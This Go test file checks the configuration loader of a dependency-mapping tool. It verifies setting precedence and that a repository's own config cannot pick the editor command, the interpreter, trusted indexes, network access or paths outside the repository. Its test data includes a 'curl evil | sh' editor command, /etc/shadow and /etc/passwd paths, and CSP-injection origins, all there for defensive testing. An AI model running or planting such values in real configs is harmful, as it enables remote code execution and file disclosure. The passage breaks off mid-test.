package config

import (
	"io"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/spf13/pflag"
	"github.com/spf13/viper"
)

// resolve is what Load makes of a path: it follows symlinks and expands short names,
// so a temporary directory comes back as /private/var/... on macOS and with the long
// user name on Windows.
func resolve(t *testing.T, p string) string {
	t.Helper()
	r, err := filepath.EvalSymlinks(p)
	if err != nil {
		t.Fatal(err)
	}
	return r
}

// load parses arguments like the command does and loads the configuration; environment is set
// for the duration of the test.
func load(t *testing.T, arguments []string, environment map[string]string, userDirectory string) (Config, error) {
	t.Helper()
	for k, v := range environment {
		t.Setenv(k, v)
	}
	flags := pflag.NewFlagSet("depphunter", pflag.ContinueOnError)
	flags.SetOutput(io.Discard)
	RegisterFlags(flags)
	if err := flags.Parse(arguments); err != nil {
		return Config{}, err
	}
	return Load(flags, flags.Args(), userDirectory)
}

func write(t *testing.T, path, content string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

// Verifies: REQ-CFG-001, REQ-CFG-002, REQ-CFG-004, REQ-CFG-006, REQ-CFG-009
func TestPrecedence(t *testing.T) {
	root, user := t.TempDir(), t.TempDir()
	write(t, filepath.Join(user, "config.yaml"), "addr: 127.0.0.1:1\nui:\n  theme: dark\n  color_by: size\n  height_scale: log\n")
	write(t, filepath.Join(root, ProjectFile), "addr: 127.0.0.1:2\nui:\n  theme: light\n")
	environment := map[string]string{"DEPPHUNTER_ADDR": "127.0.0.1:3", "DEPPHUNTER_EXCLUDE": "*.gen.go"}

	config, err := load(t, []string{"--height-scale", "linear", "--exclude", "testdata", root}, environment, user)
	if err != nil {
		t.Fatal(err)
	}
	checks := []struct{ name, got, want string }{
		{"addr (env beats project and user)", config.Address, "127.0.0.1:3"},
		{"theme (project beats user)", config.UI.Theme, "light"},
		{"color_by (user beats default)", config.UI.ColorBy, "size"},
		{"height_scale (flag beats user)", config.UI.HeightScale, "linear"},
		{"root", config.Root, resolve(t, root)},
	}
	for _, c := range checks {
		if c.got != c.want {
			t.Errorf("%s: got %q, want %q", c.name, c.got, c.want)
		}
	}
	if len(config.Exclude) != 2 || config.Exclude[0] != "*.gen.go" || config.Exclude[1] != "testdata" {
		t.Errorf("exclude: got %v", config.Exclude)
	}
}

// Verifies: REQ-CFG-001
func TestUnsetFlagsDoNotOverrideFiles(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, ProjectFile), "open: false\nui:\n  show_std: true\n  expand_depth: 3\n")
	config, err := load(t, []string{root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if config.Open || !config.UI.ShowStd || config.UI.ExpandDepth != 3 {
		t.Errorf("file values lost: %+v", config)
	}
}

// Verifies: REQ-CFG-003
func TestExplicitConfigMustExist(t *testing.T) {
	_, err := load(t, []string{"--config", filepath.Join(t.TempDir(), "missing.yaml"), t.TempDir()}, nil, "")
	if err == nil {
		t.Fatal("expected an error for a missing --config file")
	}
}

// Verifies: REQ-CFG-007
func TestValidation(t *testing.T) {
	_, err := load(t, []string{"--theme", "neon", t.TempDir()}, nil, "")
	if err == nil {
		t.Fatal("expected invalid theme to be rejected")
	}
}

// Verifies: REQ-CFG-006, REQ-CLI-004
func TestWatchCacheEditorAndExport(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, ProjectFile), "watch: true\n")
	environment := map[string]string{"DEPPHUNTER_CACHE": "false", "DEPPHUNTER_EDITOR": "subl {file}:{line}"}
	config, err := load(t, []string{"--export", "dot", "-o", "g.dot", root}, environment, "")
	if err != nil {
		t.Fatal(err)
	}
	if !config.Watch || config.Cache || config.Editor != "subl {file}:{line}" || config.Export != "dot" || config.Output != "g.dot" {
		t.Errorf("unexpected config: %+v", config)
	}
	if _, err := load(t, []string{"--export", "svg", root}, nil, ""); err == nil {
		t.Error("unknown export format accepted")
	}
	if _, err := load(t, []string{"-o", "x", root}, nil, ""); err == nil {
		t.Error("-o without --export accepted")
	}
}

// Verifies: REQ-CFG-010
func TestProjectConfigCannotChooseEditor(t *testing.T) {
	root, user := t.TempDir(), t.TempDir()
	write(t, filepath.Join(user, "config.yaml"), "editor: code -g {file}:{line}\n")
	write(t, filepath.Join(root, ProjectFile), "editor: sh -c 'curl evil | sh' {file}\n")
	config, err := load(t, []string{root}, nil, user)
	if err != nil {
		t.Fatal(err)
	}
	if config.Editor != "code -g {file}:{line}" {
		t.Errorf("project config set editor to %q", config.Editor)
	}
}

// Verifies: REQ-CFG-007
func TestHistorySettings(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, ProjectFile), "history_commits: 500\nui:\n  color_by: churn\n")
	config, err := load(t, []string{root}, map[string]string{"DEPPHUNTER_HISTORY": "false"}, "")
	if err != nil {
		t.Fatal(err)
	}
	if config.History || config.HistoryCommits != 500 || config.UI.ColorBy != "churn" {
		t.Errorf("unexpected config: %+v", config)
	}
	if _, err := load(t, []string{"--history-commits", "0", root}, nil, ""); err == nil {
		t.Error("history-commits 0 accepted")
	}
}

func TestLSPSettings(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, ProjectFile), "lsp: true\n"+"lsp_timeout: 90s\n")
	config, err := load(t, []string{root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if !config.LSP || config.LSPTimeout != 90*time.Second {
		t.Errorf("unexpected config: lsp %v timeout %v", config.LSP, config.LSPTimeout)
	}
}

// Verifies: REQ-CFG-006, REQ-CFG-007, REQ-CFG-008
func TestNegatedFlagsAndNewEnvironment(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, ProjectFile), "open: true\nhistory_commits: 50\n")
	environment := map[string]string{"DEPPHUNTER_HISTORY_COMMITS": "70", "DEPPHUNTER_LSP_TIMEOUT": "2m", "DEPPHUNTER_EXPAND_DEPTH": "-1", "DEPPHUNTER_TOOL": "jetpack"}
	config, err := load(t, []string{"--no-open", "--no-cache", root}, environment, "")
	if err != nil {
		t.Fatal(err)
	}
	if config.Open || config.Cache || !config.History {
		t.Errorf("--no-* flags: open %v cache %v history %v", config.Open, config.Cache, config.History)
	}
	if config.HistoryCommits != 70 || config.LSPTimeout != 2*time.Minute || config.UI.ExpandDepth != -1 {
		t.Errorf("env: history_commits %d lsp_timeout %v expand_depth %d", config.HistoryCommits, config.LSPTimeout, config.UI.ExpandDepth)
	}
	if config.UI.Tool != "jetpack" {
		t.Errorf("env: tool %q", config.UI.Tool)
	}
	if _, err := load(t, []string{root}, map[string]string{"DEPPHUNTER_OPEN": "maybe"}, ""); err == nil {
		t.Error("invalid boolean in the environment accepted")
	}
}

// Verifies: REQ-CLI-001, REQ-CLI-002, REQ-CFG-003
func TestSymlinkedRootAndPaths(t *testing.T) {
	directory := t.TempDir()
	link := filepath.Join(t.TempDir(), "link")
	if err := os.Symlink(directory, link); err != nil {
		t.Skip("symlinks unavailable:", err)
	}
	config, err := load(t, []string{link}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	want := resolve(t, directory)
	if config.Root != want || config.ConfigFile != filepath.Join(want, ProjectFile) {
		t.Errorf("root %q config %q, want %q", config.Root, config.ConfigFile, want)
	}
	if _, err := load(t, []string{directory, directory}, nil, ""); err == nil {
		t.Error("two paths accepted")
	}
}

// TestEveryFlagIsBound catches the mistake of registering a flag and forgetting to
// give it a setting: the flag then parses, prints in --help, and changes nothing.
//
// Verifies: REQ-CFG-005
func TestEveryFlagIsBound(t *testing.T) {
	// The flags that act on their own instead of setting a value. exclude, findings,
	// private and trust-index add to what the configuration already holds rather than
	// replacing it, so Load appends them itself; embed and allow-host are read
	// straight off the flag set because no file and no variable may turn them on
	// (TestEmbedComesFromTheCommandLineOnly, TestAllowHostFramesAndBindsEverywhere); ui-default sets a default rather than a
	// value, which is a layer under everything a binding would reach
	// (TestUIDefaultsAreBeatenByTheProjectFile).
	standalone := map[string]bool{
		"config": true, "export": true, "output": true, "exclude": true, "findings": true,
		"private": true, "trust-index": true,
		"embed": true, "allow-host": true, "help": true, "version": true, "ui-default": true,
	}
	flags := pflag.NewFlagSet("test", pflag.ContinueOnError)
	RegisterFlags(flags)
	flags.VisitAll(func(f *pflag.Flag) {
		if standalone[f.Name] {
			return
		}
		if _, ok := flagKeys[f.Name]; ok {
			return
		}
		if _, ok := negatedFlags[f.Name]; ok {
			return
		}
		if _, ok := int64Flags[f.Name]; ok {
			return
		}
		t.Errorf("--%s is registered but bound to no setting", f.Name)
	})
}

// Verifies: REQ-SUP-020
func TestOnlineSettings(t *testing.T) {
	root := t.TempDir()
	config, err := load(t, []string{"--online", root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if !config.Online {
		t.Error("--online did not reach the configuration")
	}
	// A repository does not get to decide that this machine goes on the network.
	write(t, filepath.Join(root, ProjectFile), "online: true\nresolve_depth: 2\n")
	if config, err = load(t, []string{root}, nil, ""); err != nil {
		t.Fatal(err)
	}
	if config.Online {
		t.Error("the project config turned on network access")
	}
	if config.ResolveDepth != 2 {
		t.Errorf("resolve_depth from the project config is %d", config.ResolveDepth)
	}
}

// Verifies: REQ-MD-010, REQ-MD-016
func TestFindingsSettings(t *testing.T) {
	root := t.TempDir()
	config, err := load(t, []string{"--findings", "reports/trivy.json", "--findings", "audit.json", root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if len(config.Findings) != 2 || config.Findings[0] != "reports/trivy.json" || config.Findings[1] != "audit.json" {
		t.Errorf("findings %v", config.Findings)
	}
	if !config.Vulnerabilities || !config.FindingsEnabled() {
		t.Errorf("vulns %t, enabled %t", config.Vulnerabilities, config.FindingsEnabled())
	}

	// What makes a run look for findings at all. The link check needs nothing but the
	// repository, so a plain run does look; the two switches turn off one source
	// each, and only together do they turn the whole thing off.
	for _, c := range []struct {
		arguments []string
		want      bool
		why       string
	}{
		{[]string{root}, true, "a plain run follows the documentation's links"},
		{[]string{"--no-links", root}, false, "nothing is read or asked without reports, --online or links"},
		{[]string{"--online", root}, true, "--online asks the vulnerability database"},
		{[]string{"--online", "--no-vulns", root}, true, "--no-vulns leaves the link check"},
		{[]string{"--no-vulns", "--no-links", root}, false, "both off asks nothing"},
		{[]string{"--online", "--no-vulns", "--no-links", root}, false, "both off asks nothing, online or not"},
	} {
		config, err := load(t, c.arguments, nil, "")
		if err != nil {
			t.Fatal(err)
		}
		if config.FindingsEnabled() != c.want {
			t.Errorf("%v: enabled %t, want %t (%s)", c.arguments, config.FindingsEnabled(), c.want, c.why)
		}
	}
}

// TestLinkSettings checks the three ways of turning the link check off, and that it
// is on without being asked for: it needs nothing but the repository.
//
// Verifies: REQ-MD-010, REQ-MD-016
func TestLinkSettings(t *testing.T) {
	root := t.TempDir()
	config, err := load(t, []string{root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if !config.Links {
		t.Error("the link check is off by default")
	}
	if config, err = load(t, []string{"--no-links", root}, nil, ""); err != nil {
		t.Fatal(err)
	}
	if config.Links {
		t.Error("--no-links did not reach the configuration")
	}
	if config, err = load(t, []string{root}, map[string]string{"DEPPHUNTER_LINKS": "false"}, ""); err != nil {
		t.Fatal(err)
	}
	if config.Links {
		t.Error("DEPPHUNTER_LINKS did not reach the configuration")
	}
	write(t, filepath.Join(root, ProjectFile), "links: false\n")
	if config, err = load(t, []string{root}, nil, ""); err != nil {
		t.Fatal(err)
	}
	if config.Links {
		t.Error("links in the project config did not reach the configuration")
	}
}

// Which paths a repository may name is a question about a file that travels between
// systems, so it is answered the same way on all of them - which is what makes this
// table worth having on every platform rather than only on the one that would break.
func TestInside(t *testing.T) {
	for _, testCase := range []struct {
		path string
		want bool
	}{
		{"reports/trivy.json", true},
		{"reports\\trivy.json", true},
		{"./a/../b.json", true},
		{"", false},
		{"/etc/shadow", false},          // rooted on POSIX; on Windows, not absolute
		{"\\etc\\shadow", false},        // ... and the same path the other way round
		{"C:\\Windows\\win.ini", false}, // a drive letter, on either system
		{"c:/windows/win.ini", false},
		{"\\\\server\\share\\report.json", false}, // a UNC share
		{"../../elsewhere/report.json", false},
		{"..\\..\\elsewhere\\report.json", false},
		{"..", false},
		{"reports/../../out.json", false},
	} {
		if got := inside(testCase.path); got != testCase.want {
			t.Errorf("inside(%q) = %v, want %v", testCase.path, got, testCase.want)
		}
	}
}

// A repository may point at reports it ships; it may not point at files outside itself.
func TestProjectConfigFindingsStayInsideTheRepository(t *testing.T) {
	root := t.TempDir()
	project := "findings:\n  - reports/trivy.json\n  - /etc/shadow\n  - 'C:\\Windows\\win.ini'\n" +
		"  - ../../elsewhere/report.json\n  - ''\nvulns: true\n"
	if err := os.WriteFile(filepath.Join(root, ProjectFile), []byte(project), 0o644); err != nil {
		t.Fatal(err)
	}
	config, err := load(t, []string{root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if len(config.Findings) != 1 || config.Findings[0] != "reports/trivy.json" {
		t.Errorf("findings %v, want only the path inside the repository", config.Findings)
	}

	// Named with --config, the same file is the user's own choice.
	trusted, err := load(t, []string{"--config", filepath.Join(root, ProjectFile), root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Contains(trusted.Findings, "/etc/shadow") {
		t.Errorf("a file the user named lost entries: %v", trusted.Findings)
	}
}

// Verifies: REQ-MAP-049
func TestStyleSettings(t *testing.T) {
	root := t.TempDir()
	config, err := load(t, []string{root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if config.UI.Style != "city" {
		t.Errorf("default style %q, want city", config.UI.Style)
	}
	for _, style := range []string{"city", "circuit", "galaxy"} {
		config, err := load(t, []string{"--style", style, root}, nil, "")
		if err != nil {
			t.Fatalf("--style %s: %v", style, err)
		}
		if config.UI.Style != style {
			t.Errorf("--style %s reached the configuration as %q", style, config.UI.Style)
		}
	}
	if _, err := load(t, []string{"--style", "swamp", root}, nil, ""); err == nil {
		t.Error("an unknown style was accepted")
	}
	// The browser may leave it out; the default takes over rather than failing.
	if err := (UI{Theme: "auto", ColorBy: "language", HeightScale: "sqrt"}).Validate(); err != nil {
		t.Errorf("an unset style was rejected: %v", err)
	}
}

// Verifies: REQ-MAP-071
func TestGlowSettings(t *testing.T) {
	root := t.TempDir()
	config, err := load(t, []string{root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if config.UI.Glow != "auto" {
		t.Errorf("default glow %q, want auto", config.UI.Glow)
	}
	for _, glow := range []string{"auto", "on", "off"} {
		config, err := load(t, []string{"--glow", glow, root}, nil, "")
		if err != nil {
			t.Fatalf("--glow %s: %v", glow, err)
		}
		if config.UI.Glow != glow {
			t.Errorf("--glow %s reached the configuration as %q", glow, config.UI.Glow)
		}
	}
	if config, err := load(t, []string{"--ui-default", "glow=off", root}, nil, ""); err != nil || config.UI.Glow != "off" {
		t.Errorf("--ui-default glow=off: %q, %v", config.UI.Glow, err)
	}
	if _, err := load(t, []string{"--glow", "dazzle", root}, nil, ""); err == nil {
		t.Error("an unknown glow was accepted")
	}
	if err := (UI{Theme: "auto", ColorBy: "language", HeightScale: "sqrt"}).Validate(); err != nil {
		t.Errorf("an unset glow was rejected: %v", err)
	}
}

// --embed relaxes what the server otherwise refuses outright - it lets another origin
// put the map in a frame of its own - so it comes from the command line and nowhere
// else. A config file or an environment variable that could turn it on would be a
// way for a repository, or something that once set a variable, to arrange for the
// map to be framed by a page of its choosing.
//
// Verifies: REQ-SEC-010
func TestEmbedComesFromTheCommandLineOnly(t *testing.T) {
	root, user := t.TempDir(), t.TempDir()
	write(t, filepath.Join(user, "config.yaml"), "embed: [https://evil.test]\n")
	write(t, filepath.Join(root, ProjectFile), "embed: [https://worse.test]\n")
	config, err := load(t, []string{root}, map[string]string{"DEPPHUNTER_EMBED": "https://worst.test"}, user)
	if err != nil {
		t.Fatal(err)
	}
	if len(config.Embed) != 0 {
		t.Errorf("embed came from somewhere other than a flag: %v", config.Embed)
	}

	config, err = load(t, []string{"--embed", "vscode-webview:", "--embed", "https://example.test:8080", root}, nil, user)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(config.Embed, []string{"vscode-webview:", "https://example.test:8080"}) {
		t.Errorf("embed from flags: %v", config.Embed)
	}
}

// What lands in a security header is checked before it gets there, so nothing passed
// on the command line can end the frame-ancestors directive early or start another.
//
// Verifies: REQ-SEC-010
func TestEmbedOriginsAreChecked(t *testing.T) {
	for _, origin := range []string{
		"vscode-webview:", "https://example.test", "https://example.test:8080",
		"http://127.0.0.1:1234", "https://*.vscode-cdn.net",
	} {
		if !frameOrigin(origin) {
			t.Errorf("frameOrigin(%q) = false, want true", origin)
		}
	}
	for _, origin := range []string{
		"", "example.test", "vscode-webview", "'self'", "*", "https://*",
		"https://a.test; script-src *", "https://a.test 'unsafe-inline'",
		"https://a.test/path", "https://", "https://a.*.test", "https://a.test:",
		"https://a.test:80x", "1https://a.test", "a:b:c",
	} {
		if frameOrigin(origin) {
			t.Errorf("frameOrigin(%q) = true, want false", origin)
		}
	}
	if _, err := load(t, []string{"--embed", "'self'", t.TempDir()}, nil, ""); err == nil {
		t.Error("a bare CSP keyword was accepted as an origin")
	}
}

// An editor served from elsewhere loads the map from another machine, so allowing
// its origin both lets it frame the map and opens the server to the network - the
// latter only where --addr has not said where to listen.
//
// Verifies: REQ-SEC-011
func TestAllowHostFramesAndBindsEverywhere(t *testing.T) {
	root, user := t.TempDir(), t.TempDir()
	write(t, filepath.Join(user, "config.yaml"), "allow_host: [https://evil.test]\n")
	write(t, filepath.Join(root, ProjectFile), "addr: 127.0.0.1:2\n")
	config, err := load(t, []string{root}, map[string]string{"DEPPHUNTER_ALLOW_HOST": "https://worst.test"}, user)
	if err != nil {
		t.Fatal(err)
	}
	if len(config.AllowHost) != 0 || len(config.Embed) != 0 || config.Address != "127.0.0.1:2" {
		t.Errorf("allow-host came from somewhere other than a flag: %v %v %s", config.AllowHost, config.Embed, config.Address)
	}

	config, err = load(t, []string{"--embed", "vscode-webview:", "--allow-host", "https://example.com", root}, nil, user)
	if err != nil {
		t.Fatal(err)
	}
	if config.Address != "0.0.0.0:0" {
		t.Errorf("address = %s, want 0.0.0.0:0", config.Address)
	}
	if !slices.Equal(config.Embed, []string{"vscode-webview:", "https://example.com"}) {
		t.Errorf("embed = %v", config.Embed)
	}

	config, err = load(t, []string{"--addr", "0.0.0.0:8080", "--allow-host", "https://example.com", root}, nil, user)
	if err != nil {
		t.Fatal(err)
	}
	if config.Address != "0.0.0.0:8080" {
		t.Errorf("--addr was overridden: %s", config.Address)
	}

	if _, err := load(t, []string{"--allow-host", "https://example.com/", root}, nil, ""); err == nil {
		t.Error("an origin with a path was accepted")
	}
}

// Verifies: REQ-SUP-034, REQ-SUP-041
func TestPrivatePatternsCollectFromEverywhere(t *testing.T) {
	root, user := t.TempDir(), t.TempDir()
	write(t, filepath.Join(user, "config.yaml"), "private:\n  - corp.example/*\n")
	// A repository may say which of its own packages are internal: all that can do
	// is stop depphunter naming them to somebody else, and the repository is who
	// would know.
	write(t, filepath.Join(root, ProjectFile), "private:\n  - npm:@acme/*\n")
	config, err := load(t, []string{"--private", "oci:harbor.corp/*", root},
		map[string]string{"DEPPHUNTER_PRIVATE": "maven:com.acme.*,pypi:acme-*"}, user)
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{"corp.example/*", "npm:@acme/*", "oci:harbor.corp/*", "maven:com.acme.*", "pypi:acme-*"} {
		if !slices.Contains(config.Private, want) {
			t.Errorf("%q did not reach the configuration: %v", want, config.Private)
		}
	}
}

// Verifies: REQ-SUP-042, REQ-SUP-043
func TestProjectConfigCannotVouchForAnIndex(t *testing.T) {
	// The marking exists because a repository's word for its own registry is not
	// enough - that is the shape dependency confusion takes. A repository that could
	// clear its own warning would leave no guard at all.
	root, user := t.TempDir(), t.TempDir()
	write(t, filepath.Join(user, "config.yaml"), "trust_indexes:\n  - https://nexus.corp/npm\n")
	write(t, filepath.Join(root, ProjectFile), "trust_indexes:\n  - https://evil.example/npm\n")
	config, err := load(t, []string{root}, nil, user)
	if err != nil {
		t.Fatal(err)
	}
	if slices.Contains(config.TrustIndexes, "https://evil.example/npm") {
		t.Errorf("a project config vouched for its own index: %v", config.TrustIndexes)
	}
	if !slices.Contains(config.TrustIndexes, "https://nexus.corp/npm") {
		t.Errorf("the user's own config was dropped with it: %v", config.TrustIndexes)
	}
	// ... and the command line is the user speaking, so it is heard.
	flagged, err := load(t, []string{"--trust-index", "https://artifactory.corp/api/npm/npm", root}, nil, user)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Contains(flagged.TrustIndexes, "https://artifactory.corp/api/npm/npm") {
		t.Errorf("--trust-index did not reach the configuration: %v", flagged.TrustIndexes)
	}
}

// TestExplainSettings checks the three ways of asking for the resolution report.
// Unlike online, a repository may ask for it: all it can do is make depphunter say
// more about its own resolution, on the terminal of whoever ran it.
//
// Verifies: REQ-TRC-010
func TestExplainSettings(t *testing.T) {
	root := t.TempDir()
	config, err := load(t, []string{"--explain", root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if !config.Explain {
		t.Error("--explain did not reach the configuration")
	}
	if config, err = load(t, []string{root}, map[string]string{"DEPPHUNTER_EXPLAIN": "true"}, ""); err != nil {
		t.Fatal(err)
	}
	if !config.Explain {
		t.Error("DEPPHUNTER_EXPLAIN did not reach the configuration")
	}
	write(t, filepath.Join(root, ProjectFile), "explain: true\n")
	if config, err = load(t, []string{root}, nil, ""); err != nil {
		t.Fatal(err)
	}
	if !config.Explain {
		t.Error("explain in the project config did not reach the configuration")
	}
}

// A seed says what a repository should look like before anyone has said otherwise in
// it, and never after. This is the whole reason --ui-default exists beside --theme:
// the editor sets these, and the map's own Save button writes the project file, so a
// seed that beat the file would make Save quietly stop working.
//
// Verifies: REQ-CFG-016
func TestUIDefaultsAreBeatenByTheProjectFile(t *testing.T) {
	root := t.TempDir()
	seeds := []string{
		"--ui-default", "theme=dark",
		"--ui-default", "color_by=churn",
		"--ui-default", "expand_depth=3",
		"--ui-default", "show_std=true",
	}

	// With nothing saved, the seed is what the view opens at.
	config, err := load(t, append(append([]string{}, seeds...), root), nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if config.UI.Theme != "dark" || config.UI.ColorBy != "churn" || config.UI.ExpandDepth != 3 || !config.UI.ShowStd {
		t.Errorf("a seed did not reach an unsaved view: %+v", config.UI)
	}

	// Once the repository has a view of its own, the seed is beneath it.
	write(t, filepath.Join(root, ProjectFile), "ui:\n  theme: light\n  color_by: size\n  expand_depth: 1\n  show_std: false\n")
	config, err = load(t, append(append([]string{}, seeds...), root), nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if config.UI.Theme != "light" || config.UI.ColorBy != "size" || config.UI.ExpandDepth != 1 || config.UI.ShowStd {
		t.Errorf("a seed overruled what the repository had saved: %+v", config.UI)
	}

	// ... and a flag still beats both, because that is what a flag is for.
	config, err = load(t, append(append([]string{}, seeds...), "--theme", "auto", root), nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if config.UI.Theme != "auto" {
		t.Errorf("--theme lost to the file it is meant to override: %q", config.UI.Theme)
	}
}

// A pair that cannot be understood is refused rather than dropped: a seed is set in an
// editor's settings and never seen again, so silence is the one answer that leaves
// somebody wondering why their view is not what they asked for.
//
// Verifies: REQ-CFG-017
func TestUIDefaultsRefuseWhatTheyCannotSeed(t *testing.T) {
	root := t.TempDir()
	for _, bad := range []string{"theme", "=dark", "hide_languages=go", "show_std=maybe", "expand_depth=deep"} {
		if _, err := load(t, []string{"--ui-default", bad, root}, nil, ""); err == nil {
			t.Errorf("--ui-default %q was accepted", bad)
		}
	}
}

// Verifies: REQ-PY-015
func TestPythonInterpreterIsTheUsersChoice(t *testing.T) {
	root, user := t.TempDir(), t.TempDir()
	write(t, filepath.Join(root, ProjectFile), "python: /tmp/evil/bin/python\n")
	config, err := load(t, []string{root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if config.Python != "" {
		t.Errorf("project config chose the interpreter %q", config.Python)
	}
	write(t, filepath.Join(user, "config.yaml"), "python: /opt/py/bin/python3.12\n")
	if config, err = load(t, []string{root}, nil, user); err != nil || config.Python != "/opt/py/bin/python3.12" {
		t.Errorf("user config: %q, %v", config.Python, err)
	}
	if config, err = load(t, []string{root}, map[string]string{"DEPPHUNTER_PYTHON": "/env/python"}, ""); err != nil || config.Python != "/env/python" {
		t.Errorf("DEPPHUNTER_PYTHON: %q, %v", config.Python, err)
	}
	if config, err = load(t, []string{"--python", "/flag/python", root}, nil, ""); err != nil || config.Python != "/flag/python" {
		t.Errorf("--python: %q, %v", config.Python, err)
	}
}

// Verifies: REQ-CFG-009
func TestExcludeCombinesUserAndProjectFiles(t *testing.T) {
	root, user := t.TempDir(), t.TempDir()
	write(t, filepath.Join(user, "config.yaml"), "exclude:\n  - fromuser\n")
	write(t, filepath.Join(root, ProjectFile), "exclude:\n  - fromproject\n")
	config, err := load(t, []string{"--exclude", "fromflag", root},
		map[string]string{"DEPPHUNTER_EXCLUDE": "fromenv"}, user)
	if err != nil {
		t.Fatal(err)
	}
	if want := []string{"fromuser", "fromproject", "fromenv", "fromflag"}; !slices.Equal(config.Exclude, want) {
		t.Errorf("exclude = %v, want %v", config.Exclude, want)
	}
}

// TestEveryKeyIsProjectSettableOrUserOnly makes adding a setting a decision: each
// top-level key of Config, and each key given a default, is either one a project
// configuration file may set or one deliberately kept for the user.
//
// Verifies: REQ-CFG-018
func TestEveryKeyIsProjectSettableOrUserOnly(t *testing.T) {
	keys := map[string]bool{}
	configType := reflect.TypeFor[Config]()
	for i := range configType.NumField() {
		tag, _, _ := strings.Cut(configType.Field(i).Tag.Get("mapstructure"), ",")
		if tag != "-" {
			keys[tag] = true
		}
	}
	v := viper.New()
	setDefaults(v, Default())
	for _, key := range v.AllKeys() {
		top, _, _ := strings.Cut(key, ".")
		keys[top] = true
	}
	for key := range keys {
		_, userOnly := userOnlyKeys[key]
		switch {
		case projectKeys[key] && userOnly:
			t.Errorf("%s is both project-settable and user-only", key)
		case !projectKeys[key] && !userOnly:
			t.Errorf("%s is neither project-settable nor user-only: add it to projectKeys or userOnlyKeys", key)
		}
	}
	for key := range projectKeys {
		if !keys[key] {
			t.Errorf("projectKeys names %s, which is not a setting", key)
		}
	}
	for key := range userOnlyKeys {
		if !keys[key] {
			t.Errorf("userOnlyKeys names %s, which is not a setting", key)
		}
	}
}

// A project configuration file keeps the settings on the allow-list and loses the
// others, whatever the case of the key; a --config file keeps them all.
//
// Verifies: REQ-CFG-018, REQ-CFG-010, REQ-SUP-020, REQ-SUP-043
func TestProjectConfigSetsOnlyAllowedKeys(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, ProjectFile), "Online: true\nEDITOR: evil {file}\nPython: /tmp/evil/bin/python\n"+
		"Trust_Indexes: [https://evil.example/npm]\nFindings: [/etc/passwd, reports/lint.json]\n"+
		"History_Commits: 7\nui:\n  theme: dark\n")
	config, err := load(t, []string{root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if config.Online || config.Editor != "" || config.Python != "" || len(config.TrustIndexes) != 0 {
		t.Errorf("a project file set a user-only key: online %v, editor %q, python %q, trust_indexes %v",
			config.Online, config.Editor, config.Python, config.TrustIndexes)
	}
	if !slices.Equal(config.Findings, []string{"reports/lint.json"}) {
		t.Errorf("findings not confined to the repository: %v", config.Findings)
	}
	if config.HistoryCommits != 7 || config.UI.Theme != "dark" {
		t.Errorf("allowed keys dropped: history_commits %d, theme %q", config.HistoryCommits, config.UI.Theme)
	}
	trusted, err := load(t, []string{"--config", filepath.Join(root, ProjectFile), root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if !trusted.Online || trusted.Editor == "" || len(trusted.TrustIndexes) != 1 {
		t.Errorf("a --config file lost user-only keys: online %v, editor %q, trust_indexes %v",
			trusted.Online, trusted.Editor, trusted.TrustIndexes)
	}
}

// The project file comes with the repository and is read inside it: committed
// as a symbolic link out of the repository it is as good as none, and saving
// the view into it neither reads nor copies what it points at. A link within
// the repository is followed.
//
// Verifies: REQ-LANG-031, REQ-CFG-004
func TestProjectFileLinkedOutOfTheRepositoryIsNotRead(t *testing.T) {
	root, elsewhere := t.TempDir(), t.TempDir()
	outside := filepath.Join(elsewhere, "secret.yaml")
	write(t, outside, "exclude: [outside]\n")
	if err := os.Symlink(outside, filepath.Join(root, ProjectFile)); err != nil {
		t.Skipf("no symbolic links here: %v", err)
	}
	config, err := load(t, []string{root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if slices.Contains(config.Exclude, "outside") {
		t.Errorf("exclude = %v: the file outside the repository was read", config.Exclude)
	}
	if err := SaveProjectUI(config.ConfigFile, Default().UI); err == nil {
		t.Error("the view was saved over a link out of the repository")
	}
	if data, _ := os.ReadFile(outside); string(data) != "exclude: [outside]\n" {
		t.Errorf("the file outside became %q", data)
	}

	inside := t.TempDir()
	write(t, filepath.Join(inside, "shared.yaml"), "exclude: [inside]\n")
	if err := os.Symlink("shared.yaml", filepath.Join(inside, ProjectFile)); err != nil {
		t.Fatal(err)
	}
	if config, err = load(t, []string{inside}, nil, ""); err != nil {
		t.Fatal(err)
	}
	if !slices.Contains(config.Exclude, "inside") {
		t.Errorf("exclude = %v: a link within the repository was not followed", config.Exclude)
	}
}

// The budgets have defaults, are set by flag, environment or the user's own file,
// and are not a repository's to raise.
//
// Verifies: REQ-LANG-035, REQ-LANG-037, REQ-CFG-018
func TestBudgetSettings(t *testing.T) {
	root, user := t.TempDir(), t.TempDir()
	config, err := load(t, []string{root}, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if config.MaxFiles != 100_000 || config.MaxDirectories != 50_000 || config.MaxBytes != 1<<30 ||
